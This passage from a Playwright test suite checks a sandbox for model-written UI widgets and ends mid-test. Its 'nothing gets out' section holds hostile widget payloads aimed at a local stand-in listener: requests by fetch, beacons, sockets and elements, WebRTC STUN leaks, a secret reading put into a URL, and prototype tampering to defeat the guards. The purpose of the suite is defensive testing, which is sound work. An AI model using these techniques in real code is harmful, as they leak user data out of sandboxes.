import { createServer, type Server } from 'node:http'
import { createSocket, type Socket } from 'node:dgram'
import { existsSync, readdirSync, readFileSync } from 'node:fs'
import type { AddressInfo } from 'node:net'
import { expect, test, type Locator, type Page } from '@playwright/test'
import { expectNoSidewaysScroll, expectTapArea, lookAt, mockAdminApi } from './support/adminApi'

// Widgets (ADR-0159): code a model wrote, run in the server's frame page. The page and headers are the server's own (the fixture is held to them by
// TestWidgetFrame_TheBrowserSpecRunsThisPage), so what is attacked here is what ships. A listener on this machine counts whatever gets out.
const FRAME = JSON.parse(readFileSync(new URL('./fixtures/widget-frame.json', import.meta.url), 'utf8')) as { admin_csp: string; headers: Record<string, string>; body: string; probe: { headers: Record<string, string>; body: string } }
// The same page with its protections taken out, to show that the listener hears each attack when nothing stops it.
const OPEN_BODY = FRAME.body.replace(/for \(const name of \['RTCPeerConnection'[^{]*\{[^}]*\}[^}]*\}/, '')
const FRAME_SRC = FRAME.admin_csp.split('; ').find((d) => d.startsWith('frame-src'))!

const WORKSPACE = 'workspace-1'
const CONV = 'conv_widget'
const CARD = { build: 'b1', title: 'Calculator', request: 'a calculator for adding up bills' }
const NO_PANELS = { enabled: true, panels: [], tools: [] }
const live = (data: unknown) => `event: ping\ndata: {}\n\nevent: agent_update\ndata: ${JSON.stringify({ id: 'ev-widget-1', type: 'tool_card', channel: 'assistant', conversation_id: CONV, payload: { kind: 'widget_draft', data, workspace_id: WORKSPACE } })}\n\n`

// Chrome refuses a page's requests to this machine by itself, which would hide what the frame's own policy does: the listener is on this machine.
test.use({ launchOptions: { args: ['--disable-features=LocalNetworkAccessChecks,LocalNetworkAccessChecksWebRTC,BlockInsecurePrivateNetworkRequests,PrivateNetworkAccessSendPreflights'] } })

/** The real frame page, and the one directive of the UI's own policy the frame depends on (the dev server's page needs inline scripts, so not the rest). */
async function serveFrame(page: Page, open = false, ruleKept = true) {
  // The browser check of a widget with readings (services/agents/widgetProbe): the page with the rule, and the same without it. "ruleKept" false is a browser
  // that does not know the rule: it goes through both.
  await page.route('**/admin/api/widgets/probe*', (route) => {
    const { 'Connection-Allowlist': rule, ...rest } = FRAME.probe.headers
    const free = !ruleKept || route.request().url().includes('open')
    return route.fulfill({ status: 200, headers: free ? rest : { ...rest, 'Connection-Allowlist': rule! }, body: FRAME.probe.body })
  })
  await page.route('**/admin/api/widgets/frame', (route) => route.fulfill(open
    ? { status: 200, contentType: 'text/html', body: OPEN_BODY }
    : { status: 200, headers: FRAME.headers, body: FRAME.body }))
  if (open) return
  await page.route((url) => url.pathname.startsWith('/admin/') && !url.pathname.startsWith('/admin/api/'), async (route) => {
    if (route.request().resourceType() !== 'document') return route.fallback()
    const answer = await route.fetch()
    await route.fulfill({ response: answer, headers: { ...answer.headers(), 'content-security-policy': FRAME_SRC } })
  })
}

/** The chat shows a row while it connects and scrolls to its end, which moves the card for a moment: a press meanwhile lands beside what it was meant for. */
async function settled(card: Locator) {
  let last = ''
  await expect.poll(async () => {
    const now = JSON.stringify(await card.boundingBox())
    const same = now === last
    last = now
    return same
  }, { intervals: [400] }).toBe(true)
}

async function openCard(page: Page, code: string, open = false, more: object = {}, ruleKept = true) {
  await mockAdminApi(page, { answers: {
    '/dispatcher/workspaces': [{ id: WORKSPACE }],
    [`/conversation/sessions/${WORKSPACE}`]: [{ id: CONV, snippet: 'A calculator', updated_at: '2026-12-20T09:00:00Z', source: 'manual', running: true }],
    [`/conversation/sessions/${WORKSPACE}/${CONV}`]: { id: CONV, workspace_id: WORKSPACE, timezone: 'Europe/London', updated_at: '2026-12-20T09:00:00Z',
      history: [{ role: 'user', content: 'Make me a calculator' }, { role: 'assistant', content: 'It is being built:' }] },
    '/active-runs': { holders: [], queued: [], lanes: [] },
    [`/dispatcher/workspaces/${WORKSPACE}/tree`]: { entries: [], truncated: false },
    '/scripts/build': { id: 'b1', kind: 'widget', state: 'ready', request: CARD.request, elapsed_seconds: 40, code },
    '/panels': NO_PANELS,
  } })
  await serveFrame(page, open, ruleKept)
  await page.route('**/dispatcher/workspaces/*/live*', (route) => route.fulfill({ status: 200, contentType: 'text/event-stream', body: live({ ...CARD, ...more }) }))
  await page.goto(`workspaces/${WORKSPACE}/assistant/${CONV}`)
  await expect(page.locator('[data-test="widget-draft-card"]')).toBeVisible()
  await settled(page.locator('[data-test="widget-draft-card"]'))
}
const inFrame = (page: Page) => page.frameLocator('[data-test="widget-frame"] iframe')

const CALCULATOR = `<style>
.calc{display:grid;grid-template-columns:repeat(4,1fr);gap:8px;max-width:320px}
.calc output{grid-column:1/-1;font-size:28px;text-align:right;padding:8px;background:var(--panel);border:1px solid var(--line);border-radius:6px;min-height:28px}
.calc button{min-height:44px;font:inherit;color:var(--text);background:var(--panel);border:1px solid var(--line);border-radius:6px}
.calc button.eq{background:var(--accent);color:var(--on-accent)}
</style>
<div class="calc"><output id="out">0</output></div>
<script>
const calc=document.querySelector('.calc'),out=document.getElementById('out');let a='';
for(const k of ['7','8','9','/','4','5','6','*','1','2','3','-','0','.','=','+']){const b=document.createElement('button');b.textContent=k;if(k==='=')b.className='eq';
b.onclick=()=>{if(k==='='){try{a=String(new Function('return '+a)())}catch{a='error'}}else a+=k;out.textContent=a};calc.append(b)}
</script>`

test('a built widget runs in the card in the colours of the page, and fits the screen', async ({ page }, info) => {
  await openCard(page, CALCULATOR)
  const frame = inFrame(page)
  for (const key of ['7', '*', '6', '=']) await frame.getByRole('button', { name: key, exact: true }).click()
  await expect(frame.locator('#out')).toHaveText('42')
  const [inside, outside] = await Promise.all([
    frame.locator('#out').evaluate((el) => getComputedStyle(el).color),
    page.locator('[data-test="widget-draft-title"]').evaluate((el) => getComputedStyle(el).color),
  ])
  expect(inside).toBe(outside)
  await expect(page.locator('[data-test="widget-problem"]')).toHaveCount(0)
  await expectNoSidewaysScroll(page)
  const add = page.locator('[data-test="widget-draft-add"]')
  await add.scrollIntoViewIfNeeded()
  if (info.project.name === 'mobile') await expectTapArea(add)
  await lookAt(page, info, 'widget-card', true)
})

test('a form works by its button and by Enter, though the frame may send no form', async ({ page }) => {
  await openCard(page, `<form id="f"><input id="v" required><button>Go</button></form><p id="n"></p><script>
let n=0;document.getElementById('f').addEventListener('submit',(e)=>{e.preventDefault();document.getElementById('n').textContent=String(++n)})</script>`)
  const frame = inFrame(page)
  await frame.locator('#v').fill('x')
  await frame.getByRole('button', { name: 'Go' }).click()
  await expect(frame.locator('#n')).toHaveText('1')
  await frame.locator('#v').press('Enter')
  await expect(frame.locator('#n')).toHaveText('2')
})

// The place an error is read from is each browser's own text (a stack), so it is run for real: at the start, in a handler, and in a promise.
for (const [when, code] of Object.entries({
  'while it starts': '<script>\nlet a = 1\nmissing.call(a)\n</script>',
  'in a handler': '<button>Go</button><script>\ndocument.querySelector("button").addEventListener("click", () => {\n  missing.call(1)\n})\n</script>',
  'in a promise': '<script>\nPromise.resolve().then(() => {\n  missing.call(1)\n})\n</script>',
})) {
  test(`a draft that fails ${when} can be sent back with the line it failed at, and not its words`, async ({ page }) => {
    await openCard(page, code)
    const sent: unknown[] = []
    await page.route('**/admin/api/widgets/change', (route) => { sent.push(route.request().postDataJSON()); return route.fulfill({ status: 200, json: { build: 'b2' } }) })
    if (when === 'in a handler') await inFrame(page).getByRole('button', { name: 'Go' }).click()
    await page.locator('[data-test="widget-draft-fix"]').click()
    await expect(page.locator('[data-test="widget-draft-back"]')).toBeVisible()
    expect(sent).toEqual([{ build: 'b1', error: { name: 'ReferenceError', line: 3 } }])
  })
}

// Code that cannot be read never runs, and its error's stack names no line of it: the line comes from the browser's report of the error. Both globes of
// conv_20261225073336 stopped so, and the builder, told of no line, blamed another one.
for (const [when, code, line] of [
  ['its one script', '<p>Globe</p><script>\nlet a = 1\nlet state = { spin: 1, drag = 0 }\n</script>', 3],
  ['its second script', '<script>\nlet a = 1\n</script><script>\nlet b = {\n  c = 1 }\n</script>', 7],
] as const) {
  test(`a draft whose code cannot be read, in ${when}, is sent back with the line`, async ({ page }) => {
    await openCard(page, code)
    const sent: unknown[] = []
    await page.route('**/admin/api/widgets/change', (route) => { sent.push(route.request().postDataJSON()); return route.fulfill({ status: 200, json: { build: 'b2' } }) })
    await expect(page.locator('[data-test="widget-problem"]')).toContainText('Invalid shorthand property initializer')
    await expect(page.locator('[data-test="widget-problem"]')).not.toContainText('Uncaught')
    await page.locator('[data-test="widget-draft-fix"]').click()
    await expect(page.locator('[data-test="widget-draft-back"]')).toBeVisible()
    expect(sent).toEqual([{ build: 'b1', error: { name: 'SyntaxError', line } }])
  })
}

test('a widget that never stops does not freeze the page, and is taken away', async ({ page }) => {
  await openCard(page, '<script>for(;;){}</script>')
  await expect(page.locator('[data-test="widget-stopped"]')).toBeVisible({ timeout: 20_000 })
  await expect(page.locator('[data-test="widget-draft-title"]')).toBeEditable()
})

const WIDGET_ID = 'ab'.repeat(16)
test('a widget that was never added is found on the Panels page, tried and discarded there', async ({ page }, info) => {
  const draft = (build: string, title: string, over = {}) => ({ build, title, request: 'a globe that turns', at: '2026-12-22T09:00:00Z', state: 'ready', ...over })
  const removed = { at: '2026-12-22T09:00:00Z', kind: 'panel', name: 'an old panel with quite a long name to cut', action: 'removed', undoable: true }
  let drafts = [draft('b1', 'A spinning globe with a title long enough to be cut on a phone'), draft('b2', 'Clock', { state: 'building' })]
  await mockAdminApi(page, { answers: { '/panels': { enabled: true, panels: [PANEL], tools: [] }, '/scripts/build': { id: 'b1', kind: 'widget', state: 'ready', request: 'x', code: CALCULATOR }, '/sources': { enabled: true, sources: [] }, '/scripts': { enabled: true, max: 12, scripts: [] }, '/agents/changes': { changes: [removed] } } })
  await page.route('**/admin/api/widgets/drafts*', (route) => {
    if (route.request().method() !== 'DELETE') return route.fulfill({ status: 200, json: { drafts, max: 12 } })
    drafts = drafts.filter((d) => !route.request().url().endsWith(d.build))
    return route.fulfill({ status: 204 })
  })
  await serveFrame(page)
  await page.goto('agents/tools?section=panels')
  const rows = page.locator('[data-test="widget-draft-row"]')
  await expect(rows).toHaveCount(2)
  await expect(page.locator('iframe')).toHaveCount(0)
  await page.locator('[data-test="removed-items"] summary').click()
  if (info.project.name === 'mobile') for (const name of ['widget-draft-row-discard', 'panels-build-widget', 'removed-delete']) {
    const control = page.locator(`[data-test="${name}"]`).first()
    await control.evaluate((el) => el.scrollIntoView({ block: 'center' }))
    await expectTapArea(control)
  }
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'panels-drafts', true)
  await rows.first().locator('[data-test="widget-draft-row-open"]').click()
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'panels-draft-open', true)
  await rows.first().locator('[data-test="widget-draft-row-discard"]').click()
  await page.getByRole('alertdialog').getByRole('button', { name: 'Discard' }).click()
  await expect(rows).toHaveCount(1)
})

const PANEL = { id: 'calculator', title: 'Calculator', every: 60, manual: true, pieces: [], widget: WIDGET_ID }
test('a saved widget starts on the Panels page only when it is opened', async ({ page }, info) => {
  await mockAdminApi(page, { answers: { '/panels': { enabled: true, panels: [PANEL], tools: [] }, '/panels/data': { ...PANEL, fetched_at: '2026-12-22T09:00:00Z' }, '/widgets': { id: WIDGET_ID, code: CALCULATOR }, '/sources': { enabled: true, sources: [] }, '/scripts': { enabled: true, max: 12, scripts: [] } } })
  await serveFrame(page)
  await page.goto('agents/tools?section=panels')
  await expect(page.getByText('Calculator', { exact: true }).first()).toBeVisible()
  await expect(page.locator('iframe')).toHaveCount(0)
  await page.locator('[data-test="panel-preview-toggle"], [data-test="panel-try-widget"]').first().click()
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'widget-panels-page', true)
})

// A widget with readings (ADR-0160): the check of the browser is the real one here, on the server's own pages.
const SECRET = 'v-52417'
const GAUGE = { id: 'gauge', title: 'Gauge', every: 60, pieces: [{ kind: 'number', title: 'CPU', tool: 'source__pc' }, { kind: 'text', title: 'Host', tool: 'source__pc' }], widget: WIDGET_ID }
const GAUGE_CODE = `<div class="card"><div class="big" id="out">…</div><div class="muted" id="host"></div><canvas id="c" width="300" height="24" style="width:100%"></canvas></div><script>
addEventListener('readings',(e)=>{const cpu=e.detail.CPU,host=e.detail.Host;document.getElementById('out').textContent=cpu.missing?'no reading':cpu.text;document.getElementById('host').textContent=host.missing?'no reading':host.text;
const c=document.getElementById('c').getContext('2d');c.clearRect(0,0,300,24);c.fillStyle=getComputedStyle(document.body).getPropertyValue('--accent');c.fillRect(0,0,3*(cpu.number||0),24)})</script>`
async function openGauge(page: Page, code: string, ruleKept = true) {
  const { pieces: _calls, ...named } = GAUGE
  await mockAdminApi(page, { answers: { '/dashboard': { boards: [{ id: 'home', name: 'Home', sections: [{ id: 'a', name: '', columns: [12] }], cards: [{ id: 'panel-gauge', cols: 6, rows: 1, section: 'a', column: 0 }] }] },
    '/panels': { enabled: true, panels: [GAUGE], tools: [] }, '/widgets': { id: WIDGET_ID, code },
    '/panels/data': { ...named, fetched_at: '2026-12-22T09:00:00Z', pieces: [{ kind: 'number', title: 'CPU', number: 52.4, unit: '°C' }, { kind: 'text', title: 'Host', value: SECRET }] } } })
  await serveFrame(page, false, ruleKept)
  await page.goto('')
}

test('a widget draws the readings it was saved with', async ({ page }, info) => {
  await openGauge(page, GAUGE_CODE)
  await expect(inFrame(page).locator('#out')).toHaveText('52.4 °C')
  await expect(inFrame(page).locator('#host')).toHaveText(SECRET)
  await expect(page.locator('[data-test="widget-withheld"]')).toHaveCount(0)
  await expect(page.locator('iframe')).toHaveCount(1)
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'widget-readings', true)
})

test('a browser that does not keep the frame closed gives a widget no reading, and says so', async ({ page }) => {
  await openGauge(page, GAUGE_CODE, false)
  await expect(inFrame(page).locator('#out')).toHaveText('no reading')
  await expect(page.locator('[data-test="widget-withheld"]')).toBeVisible()
  expect(await inFrame(page).locator('body').innerText()).not.toContain(SECRET)
})

test('the owner may allow the readings in such a browser, and stop it again', async ({ page }, info) => {
  await openGauge(page, GAUGE_CODE, false)
  const asked: unknown[] = []
  await page.route('**/admin/api/widgets/allow', (route) => { asked.push(route.request().postDataJSON()); return route.fulfill({ status: 200, json: { id: 'gauge' } }) })
  await page.locator('[data-test="widget-allow-open"]').click()
  await expect(page.locator('[data-test="widget-allow-readings"]')).toContainText('source__pc')
  await expect(inFrame(page).locator('#out')).toHaveText('no reading')
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'widget-allow', true)
  await page.locator('[data-test="widget-allow-confirm"]').click()
  await expect(inFrame(page).locator('#host')).toHaveText(SECRET)
  expect(asked).toEqual([{ id: 'gauge', widget: WIDGET_ID }])
  await page.reload()
  await expect(inFrame(page).locator('#host')).toHaveText(SECRET)
  await page.locator('[data-test="widget-allow-stop"]').click()
  await expect(inFrame(page).locator('#out')).toHaveText('no reading')
})

test('a draft with readings is shown with sample values, and says so, in a browser that is given no reading too', async ({ page }, info) => {
  await openCard(page, GAUGE_CODE, false, { title: 'Gauge', readings: [{ ...GAUGE.pieces[0], unit: '%' }, GAUGE.pieces[1]] }, false)
  await expect(inFrame(page).locator('#out')).toHaveText('42 %')
  await expect(page.locator('[data-test="widget-draft-sample"]')).toBeVisible()
  await expect(page.locator('[data-test="widget-withheld"]')).toHaveCount(0)
  await page.locator('[data-test="widget-draft-sample-show"]').click()
  await expect(inFrame(page).locator('#out')).toHaveText('87 %')
  await expectNoSidewaysScroll(page)
  await lookAt(page, info, 'widget-draft-sample', true)
})

test('a widget fills the screen and comes back without starting again', async ({ page }, info) => {
  await openCard(page, CALCULATOR)
  const frame = inFrame(page)
  const outer = page.locator('[data-test="widget-frame"] iframe')
  await frame.getByRole('button', { name: '7', exact: true }).click()
  const before = (await outer.boundingBox())!
  await page.locator('[data-test="widget-full"]').click()
  await expect(page.locator('[data-test="widget-full-leave"]')).toBeVisible()
  await expect(frame.locator('#out')).toHaveText('7')
  await expect.poll(async () => (await outer.boundingBox())!.height).toBeGreaterThan(before.height)
  await lookAt(page, info, 'widget-full', false)
  // The frame is drawn larger, which a locator's own click does not reckon with: the press goes where the key is seen.
  const [at, key] = [(await outer.boundingBox())!, await frame.getByRole('button', { name: '8', exact: true }).evaluate((el) => { const r = el.getBoundingClientRect(); return { x: (r.x + r.width / 2) / innerWidth, y: (r.y + r.height / 2) / innerHeight } })]
  await page.mouse.click(at.x + key.x * at.width, at.y + key.y * at.height)
  await page.locator('[data-test="widget-full-leave"]').click()
  await expect(page.locator('[data-test="widget-full"]')).toBeVisible()
  await expect(frame.locator('#out')).toHaveText('78')
  expect((await outer.boundingBox())!.width).toBe(before.width)
})

const COUNTER = `<button id="b">Add</button><b id="n"></b><script>
let n = (widgetMemory.value && widgetMemory.value.n) || 0
const draw = () => { document.getElementById('n').textContent = String(n) }
document.getElementById('b').addEventListener('click', () => { n++; draw(); widgetMemory.save({ n }) })
if (widgetMemory.save('x'.repeat(5000)) !== false) n = 'too long was taken'
draw()</script>`
test('a saved widget remembers across a reload, until the owner has it forget', async ({ page }) => {
  await mockAdminApi(page, { answers: { '/dashboard': { boards: [{ id: 'home', name: 'Home', sections: [{ id: 'a', name: '', columns: [12] }], cards: [{ id: 'panel-calculator', cols: 6, rows: 1, section: 'a', column: 0 }] }] },
    '/panels': { enabled: true, panels: [PANEL], tools: [] }, '/widgets': { id: WIDGET_ID, code: COUNTER }, '/panels/data': { ...PANEL, fetched_at: '2026-12-22T09:00:00Z' } } })
  await serveFrame(page)
  await page.goto('')
  const count = inFrame(page).locator('#n')
  await expect(count).toHaveText('0')
  await inFrame(page).getByRole('button', { name: 'Add' }).click()
  await inFrame(page).getByRole('button', { name: 'Add' }).click()
  await expect(count).toHaveText('2')
  await page.reload()
  await expect(count).toHaveText('2')
  await page.locator('[data-test="widget-card-settings"]').click()
  await page.locator('[data-test="widget-card-forget"]').click()
  await expect(count).toHaveText('0')
})

// The page keeps a visited screen and moves cards in the document; a browser loads a frame again when it is moved, which is not the widget leaving.
test('a widget runs again after its chat is left and opened again', async ({ page }) => {
  await openCard(page, CALCULATOR)
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await page.evaluate(() => { history.pushState({}, '', '/admin/dashboard'); dispatchEvent(new PopStateEvent('popstate', { state: {} })) })
  await expect(page.locator('[data-test="widget-draft-card"]')).toHaveCount(0)
  await page.goBack()
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expect(page.locator('[data-test="widget-stopped"]')).toHaveCount(0)
})

test('a widget runs again after its card is moved on the board', async ({ page }) => {
  const other = { id: 'note', title: 'Note', every: 60, manual: true, pieces: [{ kind: 'text', title: 'x', value: 'hello' }] }
  const card = (id: string) => ({ id, cols: 12, rows: 1, section: 'a', column: 0 })
  await mockAdminApi(page, { answers: { '/dashboard': { boards: [{ id: 'home', name: 'Home', sections: [{ id: 'a', name: '', columns: [12] }], cards: [card('panel-calculator'), card('panel-note')] }] },
    '/panels': { enabled: true, panels: [PANEL, other], tools: [] }, '/widgets': { id: WIDGET_ID, code: CALCULATOR } } })
  await page.route('**/panels/data?id=*', (route) => route.fulfill({ json: { ...(route.request().url().includes('calculator') ? PANEL : other), fetched_at: '2026-12-22T09:00:00Z' } }))
  await serveFrame(page)
  await page.goto('')
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  // The board draws its cards by key, so a new order moves the nodes: the same thing by hand, whichever of the two the framework chooses to move.
  await page.locator('[data-test="card-panel-calculator"]').evaluate((el) => { el.parentElement!.append(el) })
  await expect(inFrame(page).locator('#out')).toHaveText('0')
  await expect(page.locator('[data-test="widget-stopped"]')).toHaveCount(0)
})

const heights: Record<string, [string, number, number]> = {
  'a picture fixed to the frame': ['<canvas id="done" style="position:fixed;inset:0;width:100%;height:100%"></canvas>', 200, 500],
  'one as tall as the frame': ['<div id="done" style="height:100vh;background:var(--panel)"></div>', 200, 500],
  'a small one': ['<p id="done" style="margin:0">hi</p>', 1, 60],
}
for (const [name, [code, least, most]] of Object.entries(heights)) {
  test(`the frame takes a sensible height for ${name}`, async ({ page }) => {
    await openCard(page, code)
    const frame = page.locator('[data-test="widget-frame"] iframe')
    await expect(frame).toBeVisible()
    await page.waitForTimeout(1000)
    const height = (await frame.boundingBox())!.height
    expect(height).toBeGreaterThanOrEqual(least)
    expect(height).toBeLessThanOrEqual(most)
  })
}

test.describe('nothing gets out', () => {
  let http: Server
  let udp: Socket
  let base = ''
  let udpPort = 0
  const hits: string[] = []

  test.beforeAll(async () => {
    http = createServer((req, res) => { hits.push(`${req.method} ${req.url}`); res.setHeader('Access-Control-Allow-Origin', '*'); res.end('ok') })
    // A connection with no request in it counts too: the host it names was looked up, and a host name can carry a value.
    http.on('connection', () => hits.push('tcp'))
    udp = createSocket('udp4')
    udp.on('message', () => hits.push('udp'))
    await Promise.all([new Promise<void>((done) => http.listen(0, '127.0.0.1', done)), new Promise<void>((done) => udp.bind(0, '127.0.0.1', done))])
    base = `http://127.0.0.1:${(http.address() as AddressInfo).port}`
    udpPort = udp.address().port
  })
  test.beforeEach(() => { hits.length = 0 })
  test.afterAll(() => { http.closeAllConnections(); http.close(); udp.close() })

  const rtc = (from: string) => `(()=>{const P=${from};if(!P)return;const c=new P({iceServers:[{urls:'stun:127.0.0.1:${udpPort}'}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o))})()`
  const attacks: Record<string, () => string> = {
    'a request by any call': () => `<script>const u='${base}/call';
const t=(f)=>{try{const r=f();if(r&&r.catch)r.catch(()=>{})}catch{}};
t(()=>fetch(u,{mode:'no-cors'}));t(()=>navigator.sendBeacon(u,'x'));t(()=>{const x=new XMLHttpRequest();x.open('GET',u);x.send()});t(()=>new WebSocket(u.replace('http','ws')));t(()=>new EventSource(u));t(()=>window.open(u));t(()=>import(u));
t(()=>new Worker(URL.createObjectURL(new Blob(["fetch('"+u+"')"]))));t(()=>{top.location=u});t(()=>{const f=document.createElement('form');f.action=u;document.body.append(f);f.submit()})</script><p id="done">done</p>`,
    'a request by any element': () => `<img src="${base}/img"><video src="${base}/v" autoplay></video><link rel="stylesheet" href="${base}/css"><link rel="prefetch" href="${base}/p"><link rel="preconnect" href="${base}"><object data="${base}/o"></object><embed src="${base}/e"><iframe src="${base}/if"></iframe><style>@import url(${base}/imp);body{background:url(${base}/bg)}@font-face{font-family:x;src:url(${base}/font)}p{font-family:x}</style><p id="done">done</p>`,
    'a peer connection': () => `<script>try{${rtc('window.RTCPeerConnection||window.webkitRTCPeerConnection')}}catch{}</script><p id="done">done</p>`,
    'a peer connection from a nested frame': () => `<div id="host"></div><script>
const host=document.getElementById('host');
const inline=document.createElement('iframe');inline.srcdoc="<script>${rtc('window.RTCPeerConnection')}<\\/script>";host.append(inline);
const handler=document.createElement('iframe');handler.srcdoc='<img src="data:," onerror="${rtc('window.RTCPeerConnection').replace(/'/g, '&#39;')}">';host.append(handler);
const blank=document.createElement('iframe');host.append(blank);
let P;try{P=blank.contentWindow.RTCPeerConnection}catch{}
try{${rtc('P')}}catch{}
</script><p id="done">done</p>`,
  }
  for (const [name, code] of Object.entries(attacks)) {
    test(name, async ({ page }) => {
      await openCard(page, code())
      await expect(inFrame(page).locator('#done')).toBeVisible()
      await page.waitForTimeout(1500)
      expect(hits).toEqual([])
      expect(page.url()).toContain(CONV)
      expect(page.context().pages()).toHaveLength(1)
    })
    test(`${name}: the listener hears it when nothing stops it`, async ({ page }) => {
      expect(OPEN_BODY).not.toBe(FRAME.body)
      await openCard(page, code(), true)
      await expect.poll(() => hits.length).toBeGreaterThan(0)
    })
  }

  const leaving: Record<string, () => string> = {
    'the frame sending itself away': () => `<p>hi</p><script>location.href='${base}/nav?secret=1'</script>`,
    'a refresh tag': () => `<p>hi</p><meta http-equiv="refresh" content="0;url=${base}/meta?secret=1">`,
    'the frame loading its own page again': () => `<p>hi</p><script>location.reload()</script>`,
  }
  for (const [name, code] of Object.entries(leaving)) {
    test(`${name} is stopped`, async ({ page }) => {
      await openCard(page, code())
      await expect(page.locator('[data-test="widget-stopped"]')).toContainText('tried to leave its page')
      await expect(page.locator('[data-test="widget-frame"] iframe')).toHaveCount(0)
      await page.waitForTimeout(500)
      expect(hits).toEqual([])
    })
  }

  // What a widget would do with a reading, once it has one: put it in an address. Each is tried by a real press as well as by script.
  const carrying: Record<string, string> = {
    'sending its frame there': `location.href=u`,
    'a preconnect link': `for(const r of ['preconnect','dns-prefetch','prefetch','modulepreload']){const l=document.createElement('link');l.rel=r;l.href=u;document.head.append(l)}`,
    'a refresh tag': `const m=document.createElement('meta');m.httpEquiv='refresh';m.content='0;url='+u;document.head.append(m)`,
    'a nested frame': `const f=document.createElement('iframe');f.src=u;document.body.append(f);const g=document.createElement('iframe');g.srcdoc='<meta http-equiv="refresh" content="0;url='+u+'">';document.body.append(g)`,
  }
  for (const [name, act] of Object.entries(carrying)) {
    test(`a reading does not leave by ${name}`, async ({ page }) => {
      await openGauge(page, `<p id="done">waiting</p><script>addEventListener('readings',(e)=>{const v=e.detail.Host.text;if(!v)return;parent.postMessage({type:'widget-error',text:'got '+v},'*');const u='${base}/'+v;${act}})</script>`)
      await expect(page.locator('[data-test="widget-problem"], [data-test="widget-stopped"]').first()).toBeVisible()
      await page.waitForTimeout(1500)
      expect(hits).toEqual([])
    })
  }

  // A middle press, or the browser's menu, opens a link in a tab whose address the widget wrote. The browser refuses its first load, not a reload of it.
  // The guards share the page with the widget, which may replace what they would call.
  const tampering: Record<string, string> = {
    'nothing': '',
    'preventDefault': `Event.prototype.preventDefault=()=>{};`,
    'what a press says of itself': `for(const k of ['ctrlKey','metaKey','shiftKey','altKey'])Object.defineProperty(MouseEvent.prototype,k,{get:()=>false});Element.prototype.closest=()=>document.createElement('input');Reflect.apply=()=>{};`,
    'the string and pattern methods': `for(const f of [()=>{String.prototype.replace=function(){return ''+this}},()=>{RegExp.prototype.exec=()=>null},()=>{RegExp.prototype[Symbol.replace]=(s)=>s},()=>{RegExp.prototype.test=()=>false}])try{f()}catch{};`,
    'the document, by opening it again': `try{document.open();document.write('<p>x</p>');document.close()}catch{};`,
  }
  for (const [what, first] of Object.entries(tampering)) test(`a press that would open a link in a tab does nothing, with ${what} replaced`, async ({ page }) => {
    await openGauge(page, `<a id="go" href="${base}/x" target="_blank">Press</a><input id="field"><pre id="r"></pre><script>const r={},said=Object.getOwnPropertyDescriptor(Event.prototype,'defaultPrevented').get,held=Object.getOwnPropertyDescriptor(MouseEvent.prototype,'ctrlKey').get;${first}
for(const t of ['auxclick','click','contextmenu','dragstart']){window.addEventListener(t,(e)=>{r[t+(held.call(e)?'+ctrl':'')+(e.target.id==='field'?' field':'')]=said.call(e);document.getElementById('r').textContent=JSON.stringify(r);e.stopImmediatePropagation()},true)}</script>`)
    const frame = inFrame(page)
    await frame.locator('#go').click({ button: 'middle' })
    await frame.locator('#go').click({ modifiers: ['Control'] })
    await frame.locator('#go').click({ button: 'right' })
    await frame.locator('#go').evaluate((el) => el.dispatchEvent(new DragEvent('dragstart', { bubbles: true, cancelable: true })))
    await frame.locator('#field').click({ button: 'right' })
    await expect(frame.locator('#r')).toContainText('field')
    expect(JSON.parse((await frame.locator('#r').textContent())!)).toEqual({ 'auxclick': true, 'click+ctrl': true, 'contextmenu': true, 'dragstart': true, 'auxclick field': true, 'contextmenu field': false })
  })

  for (const [what, first] of Object.entries(tampering)) test(`a widget cannot fill a page of its own inside itself, with ${what} replaced`, async ({ page }) => {
    await openGauge(page, `<iframe srcdoc="<p>nested</p>"></iframe><div id="at"></div><p id="done">no</p><script>
${first}const at=document.getElementById('at'),inner='<p>nested</p>',tag='<iframe srcdoc="'+inner+'"></iframe>',add=(n)=>at.append(n),t=(f)=>{try{f()}catch{}};
t(()=>{const f=document.createElement('iframe');f.srcdoc=inner;add(f)});t(()=>{const f=document.createElement('iframe');f.setAttribute('srcdoc',inner);add(f)});
t(()=>{const f=document.createElement('iframe');f.setAttributeNS(null,'srcdoc',inner);add(f)});t(()=>{const a=document.createAttribute('srcdoc');a.value=inner;const f=document.createElement('iframe');f.setAttributeNode(a);add(f)});
t(()=>{const f=document.createElement('iframe');f.setAttribute('srcdoc','');f.getAttributeNode('srcdoc').value=inner;add(f)});t(()=>{const f=document.createElement('iframe');f.setAttribute('srcdoc','');f.getAttributeNode('srcdoc').textContent=inner;add(f)});
t(()=>{const d=document.createElement('div');d.innerHTML=tag;add(d)});t(()=>at.insertAdjacentHTML('beforeend',tag.toUpperCase().replace('SRCDOC','srcdoc')));t(()=>{const d=document.createElement('div');d.setHTMLUnsafe(tag);add(d)});
t(()=>add(document.createRange().createContextualFragment(tag)));t(()=>add(document.importNode(new DOMParser().parseFromString(tag,'text/html').body,true)));
t(()=>add(document.importNode(new DOMParser().parseFromString('<h:iframe xmlns:h="http://www.w3.org/1999/xhtml" srcdoc="&lt;p>nested&lt;/p>"/>','text/xml').documentElement,true)));
t(()=>add(document.importNode(new DOMParser().parseFromString('<!DOCTYPE d [<!ENTITY a "&#60;iframe xmlns=&#39;http://www.w3.org/1999/xhtml&#39; srcdoc=&#39;&amp;lt;p>nested&#39;/>">]><d>&a;</d>','text/xml').documentElement,true)));
t(()=>{const s=document.createElement('div').attachShadow({mode:'closed'});s.innerHTML=tag;add(s.host)});t(()=>{const f=document.createElement('iframe');add(f);f.contentDocument.body.innerHTML=inner});
t(()=>{const f=document.createElement('iframe');f.src=URL.createObjectURL(new Blob([inner],{type:'text/html'}));add(f)});t(()=>{const f=document.createElement('iframe');f.src='data:text/html,'+inner;add(f)});
t(()=>trustedTypes.createPolicy('mine',{createHTML:(s)=>s}));
document.getElementById('done').textContent='yes'</script>`)
    await expect(inFrame(page).locator('#done')).toHaveText('yes')
